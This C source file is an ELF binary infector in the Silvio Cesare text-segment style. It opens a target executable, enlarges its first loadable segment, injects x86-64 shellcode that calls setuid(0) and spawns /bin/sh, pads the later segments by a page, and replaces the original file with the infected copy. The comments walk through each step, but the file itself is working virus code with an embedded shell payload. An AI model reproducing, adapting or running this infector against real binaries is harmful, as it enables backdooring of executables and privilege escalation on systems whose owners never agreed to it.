// Standard input/output library
#include <stdio.h>

// Standard library (memory allocation, utilities)
#include <stdlib.h>

// String manipulation functions
#include <string.h>

// Unix standard functions (close, write, lseek, etc.)
#include <unistd.h>

// Data types used in system calls
#include <sys/types.h>

// File control operations (open flags)
#include <fcntl.h>

// Error handling definitions
#include <errno.h>

// ELF file format structures (Elf64_Ehdr, Elf64_Phdr, etc.)
#include <elf.h>

// Linux syscall definitions
#include <asm/unistd.h>

// File metadata structure (stat)
#include <sys/stat.h>

// Memory mapping functions (mmap)
#include <sys/mman.h>

// Fixed-size integer types
#include <stdint.h>

// Define memory page size (commonly 4096 bytes in Linux)
#define PAGE_SIZE 4096

// Temporary file name used to store the infected executable
#define TMP "./infected"

// Shellcode payload (machine code)
// This shellcode spawns /bin/sh using the execve syscall
uint8_t *parasite =
    "\x48\x31\xff\xb0\x69\x0f\x05\x48\x31\xd2\x48\xbb\xff\x2f\x62\x69\x6e\x2f\x73\x68"
    "\x48\xc1\xeb\x08\x53\x48\x89\xe7\x48\x31\xc0\x50\x57\x48\x89\xe6\xb0\x3b\x0f\x05"
    "\x6a\x01\x5f\x6a\x3c\x58\x0f\x05";

// Function that performs the ELF infection
void SilvioTextInfector(char *, uint8_t *, uint8_t *, size_t, size_t);

// Program entry point
void main(int argc, char *argv[])
{
    // Structure to store file information
    struct stat sb;

    // Open the target executable file (argument passed to program)
    int HostDescriptor = open(argv[1], O_RDWR);

    // Get file metadata (size, permissions, etc.)
    fstat(HostDescriptor, &sb);

    // Map the executable file into memory
    // This allows direct modification of the binary
    uint8_t *mem = mmap(NULL, sb.st_size,
                        PROT_READ | PROT_WRITE | PROT_EXEC,
                        MAP_PRIVATE,
                        HostDescriptor,
                        0);

    // Close file descriptor (not needed anymore)
    close(HostDescriptor);

    // Call the infection routine
    SilvioTextInfector(argv[1], mem, parasite, sb.st_size, 48);
}

void SilvioTextInfector(char *HostName,
                        uint8_t *mem,
                        uint8_t *parasite,
                        size_t HostLength,
                        size_t ParasiteLength)
{
    // Virtual address where the parasite will be injected
    Elf64_Addr ParasiteVirtualAddress;

    // Offset marking the end of the host segment
    uint64_t SegmentEndOffset;

    // Pointer to ELF header
    Elf64_Ehdr *ehdr = (Elf64_Ehdr *)mem;

    // Pointer to program header table
    Elf64_Phdr *phdr = (Elf64_Phdr *)&mem[ehdr->e_phoff];

    // Pointer to section header table
    Elf64_Shdr *shdr = (Elf64_Shdr *)&mem[ehdr->e_shoff];

    // Loop through program headers to find a loadable segment
    for (int i = 0; i < ehdr->e_phnum; i++)
    {
        // Look for a LOAD segment starting at file offset 0
        if ((phdr[i].p_type == PT_LOAD) && (phdr[i].p_offset == 0))
        {
            // Calculate end of segment in file
            SegmentEndOffset = phdr[i].p_offset + phdr[i].p_filesz;

            // Calculate virtual memory address where parasite will reside
            ParasiteVirtualAddress = phdr[i].p_vaddr + phdr[i].p_filesz;

            // Extend segment size to include parasite
            phdr[i].p_filesz += ParasiteLength;
            phdr[i].p_memsz += ParasiteLength;

            // Adjust offsets of later segments
            for (int j = i + 1; j < ehdr->e_phnum; j++)
                if (phdr[j].p_offset > phdr[i].p_offset + phdr[i].p_filesz)
                    phdr[j].p_offset += PAGE_SIZE;
        }
    }

    // Adjust section headers to reflect new offsets
    for (int i = 0; i < ehdr->e_shnum; i++)
    {
        // If section is after parasite injection point
        if (shdr[i].sh_addr > ParasiteVirtualAddress)
            shdr[i].sh_offset += PAGE_SIZE;

        // If parasite is appended to the end of a section
        else if (shdr[i].sh_addr + shdr[i].sh_size == ParasiteVirtualAddress)
            shdr[i].sh_size += ParasiteLength;
    }

    // Create a temporary file for the infected binary
    int InfectedHostDescriptor = open(TMP,
                                      O_CREAT | O_WRONLY | O_TRUNC,
                                      S_IRUSR | S_IXUSR | S_IWUSR);

    // Write original host data before injection point
    write(InfectedHostDescriptor, mem, SegmentEndOffset);

    // Move memory pointer to end of segment
    mem += SegmentEndOffset;

    // Write the parasite shellcode
    write(InfectedHostDescriptor, parasite, ParasiteLength);

    // Align file to page boundary
    lseek(InfectedHostDescriptor,
          PAGE_SIZE - ParasiteLength,
          SEEK_CUR);

    // Calculate remaining bytes of original binary
    unsigned int LastChunkLength = HostLength - SegmentEndOffset;

    // Write the remaining part of the host binary
    write(InfectedHostDescriptor, mem, LastChunkLength);

    // Replace original executable with infected one
    rename(TMP, HostName);

    // Close file
    close(InfectedHostDescriptor);
}